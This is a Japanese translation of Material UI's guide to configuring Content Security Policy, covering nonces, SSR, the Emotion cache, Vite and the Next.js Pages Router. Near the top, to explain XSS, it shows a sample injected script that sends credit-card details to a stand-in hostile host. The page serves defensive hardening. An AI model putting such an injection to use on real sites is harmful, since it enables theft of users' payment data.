---
title: "コンテンツセキュリティポリシー（Content Security Policy (CSP)）"
original: "Content Security Policy (CSP)"
---

# コンテンツセキュリティポリシー（Content Security Policy (CSP)）

<p class="description">この節では、CSPの設定について詳しく説明します。</p>

:::annot
このページの要点
- CSPは任意で、Material UIはCSPを設定しなくても動きます
- 静的なサイトではnonceを作れないので、`'unsafe-inline'`を使うしかありません
- サーバーがある場合は、リクエストごとにnonceを作り、`<style>`タグとEmotionのキャッシュに渡します
- Vite、Next.jsのPages Router、styled-componentsには、それぞれ固有の設定があります
:::

## CSPとは何か、なぜ役に立つのか（What is CSP and why is it useful?）

CSPは、アセットの取得元を開発者が許可リストに書くことを求めて、クロスサイトスクリプティング（XSS）攻撃を軽減します。このリストは、サーバーからヘッダーとして返されます。たとえば、`https://example.com`でホストしているサイトがあるとします。`default-src: 'self';`というCSPのヘッダーは、`https://example.com/*`にあるアセットをすべて許可し、それ以外をすべて拒否します。ウェブサイトにXSSに弱い部分があり、エスケープしていない利用者の入力がそのまま表示される場合、攻撃者は次のようなものを入力できます。

```html
<script>
  sendCreditCardDetails('https://hostile.example');
</script>
```

この脆弱性があると、攻撃者は何でも実行できてしまいます。しかし、安全なCSPのヘッダーがあれば、ブラウザはこのスクリプトを読み込みません。

CSPについては、[MDN Web Docs](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)で詳しく読めます。

:::info
CSPは任意です。Material UIは、CSPを何も設定しなくても動きます。プロジェクトでCSPが必要なければ、このガイドはすべて飛ばしてかまいません。
:::

## 静的なウェブサイト（Static websites）

サイトを静的にホストしている場合（たとえば、S3やCDNだけの構成）、リクエストごとに一意な値を作るサーバーが無いので、nonceは使えません。その場合は、`'unsafe-inline'`が唯一の選択肢です。

```text
Content-Security-Policy:
  default-src 'self';
  style-src 'self' 'unsafe-inline';
  script-src 'self' 'unsafe-inline';
```

## サーバーサイドレンダリング（Server-Side Rendering (SSR)）

サーバーがあれば、リクエストごとに一意なnonceを作って、安全性を高められます。Material UIには、次のCSPのディレクティブが必要です。

- `style-src-elem 'nonce-<base64>'`：Material UIは[Emotion](https://emotion.sh/)を使って`<style>`タグを差し込みます。それぞれのタグに、一致するnonceが必要です。
- `style-src-attr 'unsafe-inline'`：動的な値（CSSのカスタムプロパティ、寸法、位置）のために、インラインの`style`属性を適用するコンポーネントがあります。
- `script-src 'nonce-<base64>'`：`InitColorSchemeScript`を使う場合にだけ必要です。これはインラインの`<script>`をレンダーします。

CSPのヘッダー全体は、たとえば次のようになります。

```text
Content-Security-Policy:
  default-src 'self';
  style-src-elem 'self' 'nonce-<base64>';
  style-src-attr 'unsafe-inline';
  script-src 'self' 'nonce-<base64>';
```

:::info
セキュリティのスキャナーの中には、`style-src-attr 'unsafe-inline'`を脆弱性として指摘するものがあります。インラインのスタイルは、理屈の上では[CSSを通じてデータを持ち出す](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/style-src#unsafe_inline_styles)のに使えますが、それができるのは、攻撃者がすでにページにマークアップを差し込める場合だけです。そうした差し込みは、エスケープしていない利用者の入力、悪意のあるサードパーティのスクリプトや乗っ取られたスクリプト、脆弱性のある依存パッケージから起こりえます。`style-src-attr 'unsafe-inline'`そのものが新しい攻撃の経路を開くわけではありません。そうした差し込みがすでにある場合に、防御の層が1つ減るだけです。それを防ぐには、利用者の入力をサニタイズし、信頼できるサードパーティのスクリプトだけを読み込んでください。
:::

### nonceの設定（Setting up the nonce）

nonceは、ランダムに作られ、一度だけ使われる文字列です。リクエストのたびに新しいnonceを作るサーバーのミドルウェアを足す必要があります。CSPのnonceは、Base 64でエンコードした文字列です。次のようにして作れます。

```js
import crypto from 'node:crypto';

const nonce = crypto.randomBytes(16).toString('base64'); // 128 bits of entropy
```

これで、[W3CのCSPの仕様](https://w3c.github.io/webappsec-csp/#security-nonces)の指針を満たす値ができます。

次に、このnonceをCSPのヘッダーに適用します。

```js
header('Content-Security-Policy').set(
  `default-src 'self'; style-src-elem 'self' 'nonce-${nonce}'; style-src-attr 'unsafe-inline'; script-src 'self' 'nonce-${nonce}';`,
);
```

サーバーでは、`<style>`タグにnonceを渡します。

```jsx
<style
  data-emotion={`${style.key} ${style.ids.join(' ')}`}
  nonce={nonce}
  dangerouslySetInnerHTML={{ __html: style.css }}
/>
```

続いて、Emotionがこの後の`<style>`にもnonceを付けられるように、このnonceをEmotionのキャッシュに渡す必要があります。

:::warning
`StyledEngineProvider`を`injectFirst`とともに使っていた場合は、それをEmotionの`CacheProvider`に置き換え、`prepend: true`のオプションを足す必要があります。
:::

```js
const cache = createCache({
  key: 'my-prefix-key',
  nonce: nonce,
  prepend: true,
});

function App(props) {
  return (
    <CacheProvider value={cache}>
      <Home />
    </CacheProvider>
  );
}
```

### Vite

Viteを使ってCSPを導入するときは、Viteの内部でのアセットとモジュールの扱いのために、設定しなければならない項目があります。詳しくは、[Vite Features—Content Security Policy](https://vite.dev/guide/features.html#content-security-policy-csp)を参照してください。

### Next.jsのPages Router（Next.js Pages Router）

Next.jsのPages Routerでは、[nonceを設定した](https://nextjs.org/docs/app/guides/content-security-policy#nonces)あと、2か所でnonceをEmotionのキャッシュに渡します。

1. `_document.tsx`の中：

```tsx
import {
  DocumentHeadTags,
  documentGetInitialProps,
  createEmotionCache,
} from '@mui/material-nextjs/v15-pagesRouter';
// other imports

type Props = DocumentInitialProps & DocumentHeadTagsProps & { nonce?: string };

export default function MyDocument(props: Props) {
  const { nonce } = props;

  return (
    <Html lang="en" className={roboto.className}>
      <Head>
        {/*...*/}
        <meta name="csp-nonce" content={nonce} />
        <DocumentHeadTags {...props} nonce={nonce} />
      </Head>
      <body>
        {/*...*/}
        <NextScript nonce={nonce} />
      </body>
    </Html>
  );
}

MyDocument.getInitialProps = async (ctx: DocumentContext) => {
  const { req } = ctx;
  const nonce = req?.headers['x-nonce'];
  if (typeof nonce !== 'string') {
    throw new Error('"nonce" header is missing');
  }

  const emotionCache = createEmotionCache({ nonce });
  const finalProps = await documentGetInitialProps(ctx, {
    emotionCache,
  });

  return { ...finalProps, nonce };
};
```

2. `_app.tsx`の中（`AppCacheProvider`を設定している場合）：

```tsx
import { createEmotionCache } from '@mui/material-nextjs/v15-pagesRouter';
// other imports

export default function MyApp(props: AppProps & { nonce: string }) {
  const { Component, pageProps, nonce } = props;

  const emotionCache = useMemo(() => {
    const nonce = props.nonce || getNonce();

    return createEmotionCache({ nonce });
  }, [props.nonce]);

  return (
    <AppCacheProvider {...props} emotionCache={emotionCache}>
      {/* ... */}
    </AppCacheProvider>
  );
}

function getNonce(headers?: Record<string, string | string[] | undefined>) {
  if (headers) {
    return headers['x-nonce'] as string;
  }

  if (typeof document !== 'undefined') {
    const nonceMeta = document.querySelector('meta[name="csp-nonce"]');
    if (nonceMeta) {
      return nonceMeta.getAttribute('content') || undefined;
    }
  }

  return undefined;
}

MyApp.getInitialProps = async (appContext: AppContext) => {
  const nonce = getNonce(appContext.ctx?.req?.headers);
  if (typeof nonce !== 'string') {
    throw new Error('"nonce" header is missing');
  }

  return { ...otherProps, nonce };
};
```

### styled-components

nonceの設定は簡単ではありませんが、詳しくは[このissue](https://github.com/styled-components/styled-components/issues/2363)を参考にしてください。
